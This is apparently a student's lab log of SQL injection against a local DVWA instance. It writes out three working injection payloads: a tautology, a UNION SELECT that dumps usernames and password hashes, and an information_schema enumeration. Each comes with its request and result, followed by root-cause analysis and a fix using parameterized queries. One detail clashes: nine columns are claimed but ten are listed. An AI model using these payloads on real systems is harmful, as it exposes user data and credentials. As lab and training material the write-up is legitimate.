# SQL Injection Notes — DVWA Low Security

**Target:** DVWA (local instance only) — `http://localhost/dvwa/vulnerabilities/sqli/`
**Security Level:** Low
**Date tested:** 12 December 2026
**Tester:** Liyanda Tonisi

---

## Environment

| Item | Value |
|---|---|
| Stack | LAMP |
| DVWA version |  Git reference: 5c41a21910ff71d9aabfa356193c2fb9af035661 (Author: Robin Wood) |
| Browser | Chrome |
| Proxy tool used |  Not used |

---

## Payload Log

### Payload 1

- **Input field:** User ID
- **Payload:** `' OR '1'='1`
- **Resulting query (inferred):**
  ```sql
  SELECT first_name, last_name FROM users WHERE user_id = '' OR '1'='1';
  ```
- **HTTP request (GET param observed):** `id=' OR '1'='1&Submit=Submit#`
- **Result:** Returned first/last names for **all rows** in the `users` table instead of a single user — confirms classic boolean-based (tautology) SQL injection.
- **Screenshot:** `screenshots/payload1_result.png`
- **Notes:** Returned all 5 default DVWA accounts in one response: admin/admin, Gordon/Brown, Hack/Me, Pablo/Picasso, Bob/Smith. No errors were thrown — the query executed cleanly, which confirms there was no input sanitization or type-checking on the `id` parameter at all.

### Payload 2

- **Input field:** User ID
- **Payload:** `' UNION SELECT user, password FROM users -- -`
- **Resulting query (inferred):**
  ```sql
  SELECT first_name, last_name FROM users WHERE user_id = '' UNION SELECT user, password FROM users -- -';
  ```
- **HTTP request (GET param observed):** `id=' UNION SELECT user, password FROM users -- -&Submit=Submit#`
- **Result:** Page displayed usernames and password **hashes** (MD5, typical of DVWA's default seeded accounts) in place of / alongside the normal first/last name output.
- **Screenshot:** `screenshots/payload2_result.png`
- **Notes:** Returned all 5 accounts and their MD5 password hashes: admin, gordonb, 1337, pablo, and smithy. These are DVWA's well-known default seed hashes (e.g. admin's hash corresponds to the plaintext "password" and smithy's is identical to admin's, both being "password" — visible because the two hash strings match exactly in the output). This confirms that: (1) the UNION SELECT succeeded because the column count (2) matched the original query's SELECT list, and (2) DVWA stores passwords as unsalted MD5 hashes, which are trivially reversible via lookup tables or rainbow tables once exposed like this.

### Payload 3 (optional — schema enumeration)

- **Input field:** User ID
- **Payload:** `' UNION SELECT table_name, column_name FROM information_schema.columns WHERE table_name='users' -- -`
- **Purpose:** Enumerate column names of the `users` table before crafting a targeted UNION SELECT (demonstrates the reconnaissance phase an attacker would normally perform first).
- **Result:** Returned all 9 columns of the `users` table: user_id, first_name, last_name, user, password, avatar, last_login, failed_login, role, account_enabled. This confirms the exact schema an attacker would need to craft the precise, targeted UNION SELECT used in Payload 2 — rather than guessing column names.
- **Screenshot:** `screenshots/payload3_result.png`

---

## Analysis Summary

| Payload | Technique | Data Exposed | Root Cause |
|---|---|---|---|
| `' OR '1'='1` | Boolean/tautology injection | Full `users` table name data | Unsanitized string concatenation in `WHERE` clause |
| `' UNION SELECT user, password FROM users -- -` | UNION-based injection | Usernames + password hashes | Lack of input validation + no parameterization allows arbitrary appended `SELECT` |
| `' UNION SELECT table_name, column_name FROM information_schema.columns ...` | Schema enumeration | Table/column metadata | Database allows querying `information_schema` with the same unsanitized channel |

## Key Takeaway

Every successful payload relied on the same flaw: the application trusted the `id` parameter enough to paste it directly into a SQL string. None of the payloads required special tools — just a browser and knowledge of SQL syntax. The fix (prepared statements / parameterized queries, see README.md §7) closes all three payload classes at once because the database stops treating user input as part of the query's logic altogether.

## Remediation Reference

See `README.md` section 7, and PortSwigger Web Security Academy: https://portswigger.net/web-security/sql-injection